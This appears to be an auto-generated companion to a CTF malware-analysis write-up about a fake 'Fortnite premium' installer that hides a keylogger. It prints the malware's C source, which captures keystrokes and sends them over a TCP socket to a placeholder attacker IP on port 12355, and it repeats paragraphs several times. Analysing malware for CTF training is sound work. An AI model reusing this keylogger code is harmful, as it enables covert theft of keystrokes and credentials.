# Fortnite 497 - Malware Analysis Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7B7AA5561E0E0123`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Malware Analysis/Fortnite/readme.md
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/Fortnite/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

God dammit. Someone told me this is fortnite premium with unlimited Vbucks. I reversed it and ITS NOT FORTNITE. Flag format: <REDACTED_FLAG>

## Concept

God dammit. Someone told me this is fortnite premium with unlimited Vbucks. I reversed it and ITS NOT FORTNITE. Flag format: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Fortnite 497 - Malware Analysis Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- TL;DR
- TL;DR (command 2)
- TL;DR (command 3)
- Initial Analysis

## Phases

### analysis: TL;DR

Malware Type: Keylogger This is a keylogger since it listens to low level keystrokes and sends them to a remote server for the attacker to access. commentedFlag: {battle_pass} ServerIp: {target_ip} Port Number: 12355 bufferSize: 26 flag: <REDACTED_FLAG>

```c
void logk(int vkCode) {
    WCHAR keyName[2] = {0};
    BYTE keyboardState[256] = {0};
    GetKeyboardState(keyboardState);

    HKL layout = GetKeyboardLayout(0);
    int result = ToUnicode(vkCode, 0, keyboardState, keyName, 2, 0);

    if (result > 0) {
        buffer[count++] = keyName[0];
    } else {
        switch (vkCode) {
            case VK_SPACE: buffer[count++] = ' '; break;
            case VK_TAB: buffer[count++] = '\t'; break;
            case VK_RETURN: buffer[count++] = '\n'; break;
            case VK_BACK: buffer[count++] = '\b'; break;
            default: buffer[count++] = '?'; break;
        }
    }

    if (count == 25) {
        buffer[25] = '\0';
        sendlog();
        count = 0;
    }
}
```

### analysis: TL;DR (command 2)

Malware Type: Keylogger This is a keylogger since it listens to low level keystrokes and sends them to a remote server for the attacker to access. commentedFlag: {battle_pass} ServerIp: {target_ip} Port Number: 12355 bufferSize: 26 flag: <REDACTED_FLAG>

```c
// Here
// {battle_pass}
// You're welcome
```

### analysis: TL;DR (command 3)

Malware Type: Keylogger This is a keylogger since it listens to low level keystrokes and sends them to a remote server for the attacker to access. commentedFlag: {battle_pass} ServerIp: {target_ip} Port Number: 12355 bufferSize: 26 flag: <REDACTED_FLAG>

```c
server.sin_addr.s_addr = inet_addr("{target_ip}");
```

### analysis: Initial Analysis

For this task, we're provided with the malware executable with its source code. Upon executing it, an installation window appears. It's obviously a cover for the malware's main process. Scanning the include lines for hints, one library stands out which is the winsock2.h. The main program is probably using it to create a socket for remote access for the attacker, possibly a Remote Access Trojan or a Backdoor... Moving on to the logk function. Its main purpose to summarize is listening to any key

```c
#include 
#include 
#include 
#include
```

### analysis: Initial Analysis (command 2)

For this task, we're provided with the malware executable with its source code. Upon executing it, an installation window appears. It's obviously a cover for the malware's main process. Scanning the include lines for hints, one library stands out which is the winsock2.h. The main program is probably using it to create a socket for remote access for the attacker, possibly a Remote Access Trojan or a Backdoor... Moving on to the logk function. Its main purpose to summarize is listening to any key

```c
void logk(int vkCode) {
    WCHAR keyName[2] = {0};
    BYTE keyboardState[256] = {0};
    GetKeyboardState(keyboardState);

    HKL layout = GetKeyboardLayout(0);
    int result = ToUnicode(vkCode, 0, keyboardState, keyName, 2, 0);

    if (result > 0) {
        buffer[count++] = keyName[0];
    } else {
        switch (vkCode) {
            case VK_SPACE: buffer[count++] = ' '; break;
            case VK_TAB: buffer[count++] = '\t'; break;
            case VK_RETURN: buffer[count++] = '\n'; break;
            case VK_BACK: buffer[count++] = '\b'; break;
            default: buffer[count++] = '?'; break;
        }
    }

    if (count == 25) {
        buffer[25] = '\0';
        sendlog();
        count = 0;
    }
}
```

### analysis: Initial Analysis (command 3)

For this task, we're provided with the malware executable with its source code. Upon executing it, an installation window appears. It's obviously a cover for the malware's main process. Scanning the include lines for hints, one library stands out which is the winsock2.h. The main program is probably using it to create a socket for remote access for the attacker, possibly a Remote Access Trojan or a Backdoor... Moving on to the logk function. Its main purpose to summarize is listening to any key

```c
void sendlog() {
    WSADATA wsaData;
    SOCKET sock;
    struct sockaddr_in server;

    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        printf("WSAStartup failed: %d\n", WSAGetLastError());
        return;
    }

    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCKET) {
        printf("Could not create socket! Error: %d\n", WSAGetLastError());
        WSACleanup();
        return;
    }

    server.sin_addr.s_addr = inet_addr("{target_ip}");
    server.sin_family = AF_INET;
    server.sin_port = htons(12355);

    if (connect(sock, (struct sockaddr *)&server, sizeof(server)) < 0) {
        closesocket(sock);
        WSACleanup();
        return;
    }

    send(sock, buffer, strlen(buffer), 0);

    closesocket(sock);
    WSACleanup();
}
```

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Malware Analysis/Fortnite/readme.md`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/Fortnite/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
